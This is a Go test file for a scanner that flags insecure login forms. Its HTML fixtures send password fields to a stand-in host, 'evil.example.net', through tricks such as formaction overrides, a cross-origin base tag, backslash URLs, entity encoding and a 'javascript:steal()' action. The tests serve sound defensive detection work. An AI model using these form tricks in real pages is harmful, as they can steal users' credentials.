package loginform

import (
	"strings"
	"testing"

	"github.com/juraijmughal378-png/b0la-hunt3r/go/internal/models"
)

// Hardening wave 13 (2026-12-16): only real form elements as
// a browser builds them.

func hard13Page(body string) models.Exchange {
	return models.Exchange{IdentityLabel: "alice", Method: "GET", Status: 200,
		URL: "https://app.example.test/login", ResponseBody: body}
}

func hard13Verdicts(entries []Entry) map[string]Entry {
	out := map[string]Entry{}
	for _, e := range entries {
		out[e.Verdict] = e
	}
	return out
}

// Commented/template/script-string forms, data-* lookalikes
// and a disabled password field submit nothing.
func TestHardeningInertAndLookalikeForms(t *testing.T) {
	bodies := []string{
		`<!-- <form action="http://evil.example.net"><input type="password"></form> -->`,
		`<template><form action="http://evil.example.net"><input type="password"></form></template>`,
		`<script>var s='<form action="http://evil.example.net"><input type="password"></form>';</script>`,
		`<form method="post" data-action="http://evil.example.net"><input type="text" data-type="password"></form>`,
		`<form method="post" action="https://evil.example.net"><input type="password" disabled></form>`,
		`<form method="dialog"><input type="password"></form>`,
	}
	for _, body := range bodies {
		if got := Analyze([]models.Exchange{hard13Page(body)}); len(got) != 0 {
			t.Fatalf("body %s flagged %+v", body, got)
		}
	}
}

// Duplicate attributes keep the first value, unquoted and
// entity-encoded attributes count, ">" inside a quoted
// value does not truncate, and an unclosed form still
// submits.
func TestHardeningAttributeParsingAsBrowser(t *testing.T) {
	// First action/method win: safe form, quiet inventory.
	safe := `<form action="/login" action="http://evil.example.net" method="post" method="get">` +
		`<input type="password" autocomplete="off"></form>`
	by := hard13Verdicts(Analyze([]models.Exchange{hard13Page(safe)}))
	if _, ok := by[VerdictPasswordOverHTTP]; ok {
		t.Fatalf("duplicate second action convicted: %+v", by)
	}
	if _, ok := by[VerdictPasswordViaGET]; ok {
		t.Fatalf("duplicate second method convicted: %+v", by)
	}
	loud := []string{
		`<form method=post action=http://evil.example.net/login><input type=password autocomplete=off></form>`,
		`<form method="post" action="http&#58;//evil.example.net/login"><input type="pass&#119;ord" autocomplete="off"></form>`,
		`<form title="a>b" method="post" action="http://evil.example.net/login"><input type="password" autocomplete="off"></form>`,
		`<form method="post" action="http://evil.example.net/login"><input type="password" autocomplete="off">`,
		`<form method="put"><input type="password" autocomplete="off"></form>`, // invalid method defaults to GET
	}
	for _, body := range loud {
		got := Analyze([]models.Exchange{hard13Page(body)})
		found := false
		for _, e := range got {
			if e.Loud {
				found = true
			}
		}
		if !found {
			t.Fatalf("body %s entries = %+v, want a loud verdict", body, got)
		}
	}
}

// Submitter overrides, form= association, a cross-origin
// <base>, backslash authorities and script actions are the
// submission a browser makes; a default-port/trailing-dot
// same host is not cross-origin.
func TestHardeningEffectiveSubmission(t *testing.T) {
	loud := []string{
		`<form method="post" action="/login"><input type="password" autocomplete="off">` +
			`<button formaction="http://evil.example.net/x">go</button></form>`,
		`<form method="post" action="/login"><input type="password" autocomplete="off">` +
			`<input type="submit" formmethod="get"></form>`,
		`<form id="f" method="post" action="http://evil.example.net/x"></form>` +
			`<input form="f" type="password" autocomplete="off">`,
		`<base href="http://evil.example.net/"><form method="post" action="login">` +
			`<input type="password" autocomplete="off"></form>`,
		`<form method="post" action="https:\\evil.example.net\login">` +
			`<input type="password" autocomplete="off"></form>`,
		`<form method="post" action="javascript:steal()"><input type="password" autocomplete="off"></form>`,
	}
	for _, body := range loud {
		got := Analyze([]models.Exchange{hard13Page(body)})
		found := false
		for _, e := range got {
			if e.Loud {
				found = true
			}
		}
		if !found {
			t.Fatalf("body %s entries = %+v, want a loud verdict", body, got)
		}
	}
	for _, action := range []string{
		"https://app.example.test:443/login",
		"https://app.example.test./login",
	} {
		body := `<form method="post" action="` + action + `">` +
			`<input type="password" autocomplete="off"></form>`
		by := hard13Verdicts(Analyze([]models.Exchange{hard13Page(body)}))
		if _, ok := by[VerdictCrossOriginAction]; ok {
			t.Fatalf("action %s convicted cross-origin: %+v", action, by)
		}
	}
}

// Autocomplete token lists and a form-level autocomplete=off
// are restrictions; a huge body is bounded.
func TestHardeningAutocompleteShapesAndHuge(t *testing.T) {
	for _, body := range []string{
		`<form method="post"><input type="password" autocomplete="section-blue current-password"></form>`,
		`<form method="post" autocomplete="off"><input type="password"></form>`,
	} {
		by := hard13Verdicts(Analyze([]models.Exchange{hard13Page(body)}))
		if _, ok := by[VerdictAutocompleteOn]; ok {
			t.Fatalf("body %s flagged autocomplete: %+v", body, by)
		}
	}
	huge := hard13Page(strings.Repeat("x", maxBodyScan+10) +
		`<form method="get"><input type="password"></form>`)
	if got := Analyze([]models.Exchange{huge}); len(got) != 0 {
		t.Fatalf("form beyond scan bound flagged %+v", got)
	}
}
